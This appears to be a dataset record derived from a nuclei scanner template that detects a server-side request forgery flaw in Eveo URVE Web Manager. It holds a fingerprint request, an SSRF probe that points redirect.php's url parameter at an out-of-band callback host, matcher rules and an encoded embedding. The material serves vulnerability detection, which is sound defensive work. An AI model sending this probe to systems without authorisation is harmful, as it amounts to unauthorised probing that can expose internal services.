# Slot: d1ee1ceee7d81b3e
## Domain
security/nuclei/high

## Invariant
Eveo URVE Web Manager - Server-Side Request Forgery

## Context
tags: cve, cve2025, eveo, ssrf, oast, oob, vuln
cwe: 
provenance: nuclei-templates/http/cves/2025/CVE-2025-36845.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/urve/site/login.html?lang=en']
- mimic:http_request method=GET paths=['{{BaseURL}}/_internal/redirect.php?url=http://{{interactsh-url}}']

## Gate
- dsl part=body values=["contains(body, 'URVE Web Manager')", 'status_code == 200'] cond=and
- word part=interactsh_protocol values=['dns'] cond=or

## Embedding
8vb56h3yA/v2/Q7u/gf7CekGEAcaAgXw4hP9/erQEuH2+Q//CvT+9vgM6/r78wQQDREJ+vsbG+8hEQEIBfXUCw8TB+X6/egB7gkHF/v6BPPkAv0ABvwFGSgW+vAnBPMDEgr1d/EFAfMdDAPqEg79CRHbC/35C/H7/PAcAQIIEB0KFv0B9v8SBO3sD/Pl/wD7ARX1DfvfBiTi9PQDBRH18gvm/zj/yPwdCQL7+gDrB+7/B/4GAQPqDAXv5gcOAOv24/8VDwLx/O0g/voD7fkB8foM+gMPD9sA/RAJBNj+7IHz8fDvBQcA/P0TI/DgAAMW8QUC6PH0Aw4DOgf63xUKFtAB9wcbGAgD/wLqEfYGCAkXAxYCDwj17en7Agz8+eEi+AnvN+QBK/r6Av3l8QkKDgsW/f0T8gUUDgju9PQW75MHFQ//9wXs3gcECvbyBC0T7hb1BANA/u8N+RQABfQIIPsI/v0ADfH0BfYXA+0ABBXw/vP09RUg+v/2EwP6CxPx

## Metadata
- source: marked
- severity: high
